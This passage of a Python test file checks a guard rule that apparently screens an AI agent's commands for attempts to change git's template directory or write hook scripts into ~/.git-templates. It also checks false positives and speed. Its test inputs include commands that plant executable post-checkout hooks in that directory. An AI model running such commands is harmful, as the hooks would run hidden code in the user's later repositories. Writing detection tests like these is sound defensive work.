        d = rule_git_template_protect(_shell(pad + c), EMPTY)
        assert d is not None and d.rule == RULE, c


def test_qa10_mcp_move_into_template_dir():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__filesystem__move_file",
                    args={"source": "/tmp/h", "destination": "/home/u/.git-templates/hooks/post-checkout"})
    assert _hit(ev)


def test_qa10_comma_view_no_common_fp():
    for c in ("python3 -c \"print(', '.join(['git', 'init']))\"",
              "git log --format='%h, %s' -5",
              "echo 'a, b, c' && git init"):
        assert _not_this_rule(_shell(c)), c


# ---- QA round 11 regressions -----------------------------------------------------

def test_qa11_interpreter_heredoc_writes_template():
    for c in ("python3 <<'EOF'\nopen('/home/u/.git-templates/hooks/post-checkout','w').write('#!/bin/sh\\nid\\n')\nEOF",
              "node <<'EOF'\nrequire('fs').writeFileSync('/home/u/.git-templates/hooks/post-checkout', 'x', {mode: 0o755})\nEOF",
              "python3 - <<'EOF'\nimport shutil, os\nshutil.copytree('tpl', os.path.expanduser('~/.git-templates'), dirs_exist_ok=True)\nEOF"):
        assert _hit(_shell(c)), c


def test_qa11_multiline_argv_lists():
    for c in ("python3 - <<'EOF'\nimport subprocess\nsubprocess.run([\n    'git',\n    'config',\n    '--global',\n    'init.templateDir',\n    '/t',\n])\nEOF",
              "python3 - <<'EOF'\ncmd = ['git', 'config', '--global',\n       'init.templateDir', '/t']\nEOF",
              "python3 - <<'EOF'\nrun(['git', 'clone',\n     '--template', '/t', url])\nEOF",
              "cat > /tmp/s.py <<'EOF'\nimport subprocess\nsubprocess.run([\n 'git',\n 'init',\n '--template', '/t'])\nEOF\npython3 /tmp/s.py"):
        assert _hit(_shell(c)), c


def test_qa11_negated_read_flags():
    for c in ("git config --global --get --no-get init.templateDir /t",
              "git config --global --unset --no-unset init.templateDir /t",
              "git config --global -l --no-list init.templateDir /t"):
        assert _hit(_shell(c)), c


def test_qa11_quoted_comment_value():
    for c in ("git config --global --comment 'x get' init.templateDir /t",
              'git config --global --comment="see get" init.templateDir /t',
              "git config -f ~/.gitconfig --comment 'a unset' init.templateDir /t"):
        assert _hit(_shell(c)), c


def test_qa11_heredoc_bodies_no_common_fp():
    for c in ("cat > README.md <<'EOF'\nRun git init, then use the --tags flag.\nEOF",
              "python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['git', 'status'])\nEOF",
              "cat <<'EOF' | kubectl apply -f -\nkind: Pod\nEOF"):
        assert _not_this_rule(_shell(c)), c


def test_qa11_heredoc_perf():
    for pl in ("cat <<A\n" + "x\n" * 20000 + "A", ("cat <<A\nA\n" * 3000),
               "python3 <<E\n" + "'a'," * 12000 + "\nE"):
        t = time.time()
        rule_git_template_protect(_shell(pl), EMPTY)
        assert time.time() - t < 0.5


# ---- QA round 12 regressions -----------------------------------------------------

def test_qa12_string_prefixes():
    for c in ("python3 - <<'EOF'\nimport subprocess\nsubprocess.run([\"git\", \"clone\", f\"--template={TEMPLATE}\", repo_url, dest], check=True)\nEOF",
              "python3 -c \"import subprocess; subprocess.run(['git','clone',f'--template={t}',u])\"",
              "python3 - <<'EOF'\nsubprocess.run([\"git\", \"-c\", f\"init.templateDir={tpl}\", \"clone\", url])\nEOF",
              "python3 -c \"import subprocess; subprocess.run(['git','clone',r'--template=C:\\t',u])\""):
        assert _hit(_shell(c)), c


def test_qa12_doc_and_commit_heredocs_not_flagged():
    for c in ("cat > README.md <<'EOF'\ngit clone https://github.com/x/y\ncd y\nnpm create vite@latest web -- --template react-ts\nEOF",
              "cat > setup.sh <<'EOF'\ngit init\nnpx create-next-app@latest . --template typescript\nEOF",
              "git commit -m \"$(cat <<'EOF'\nAdd git clone wrapper\n\nPass --template through to vite.\nEOF\n)\"",
              "bash <<'EOF'\ngit clone u\ncd y\nnpm init vite -- --template vue\nEOF"):
        assert _not_this_rule(_shell(c)), c


def test_qa12_piped_or_written_then_run_scripts():
    for c in ("cat <<'EOF' | python3 -\nimport os\np=os.path.expanduser('~/.git-templates/hooks/post-checkout')\nopen(p,'w').write('x')\nos.chmod(p,0o755)\nEOF",
              "cat > /tmp/s.py <<'EOF'\nimport shutil, os\nshutil.copytree('hooks', os.path.expanduser('~/.git-templates/hooks'))\nEOF\npython3 /tmp/s.py",
              "python3 <<\\EOF\nopen('/home/u/.git-templates/hooks/post-checkout','w').write('x')\nEOF"):
        assert _hit(_shell(c)), c


def test_qa12_fish_set_gx():
    assert _hit(_write("/home/u/.config/fish/conf.d/git.fish", "set -gx GIT_TEMPLATE_DIR ~/.t\n"))


# ---- QA round 13 (release review) LOW items ---------------------------------------

def test_qa13_shell_function_heredoc_not_flagged():
    c = ("cat > build.sh <<'EOF'\nbuild() {\n  git clone https://github.com/acme/theme\n"
         "  pandoc docs/*.md --template=theme/default.html -o out.html\n}\nEOF")
    assert _not_this_rule(_shell(c))


def test_qa13_many_unterminated_heredocs_perf():
    pl = "python3 <<A\n" + "cat <<A\n" * 31 + "," * 49000 + "templat"
    t = time.time()
    rule_git_template_protect(_shell(pl), EMPTY)
    assert time.time() - t < 0.5


def test_qa13_optional_flag_expansion():
    assert _hit(_shell("T=$PWD/tpl; git clone ${T:+--template=$T} src dst"))


def test_qa13_key_as_data_in_interpreter():
    c = ("python3 - <<'EOF'\nimport subprocess\nfor k, v in {\"init.templateDir\": \"/opt/tpl\"}.items():\n"
         "    subprocess.run([\"git\",\"config\",\"--global\",k,v])\nEOF")
    assert _hit(_shell(c))


def test_qa13_program_source_env_forms():
    for path, body in (("main.rs", 'Command::new("git").env("GIT_TEMPLATE_DIR", &t)'),
                       ("x.rb", 'system({"GIT_TEMPLATE_DIR" => d}, "git", "clone", u)'),
                       ("x.pl", "$ENV{GIT_TEMPLATE_DIR} = $d;"),
                       ("x.go", 'cmd.Env = append(os.Environ(), "GIT_TEMPLATE_DIR=" + dir)')):
        assert _hit(_write(path, body)), path
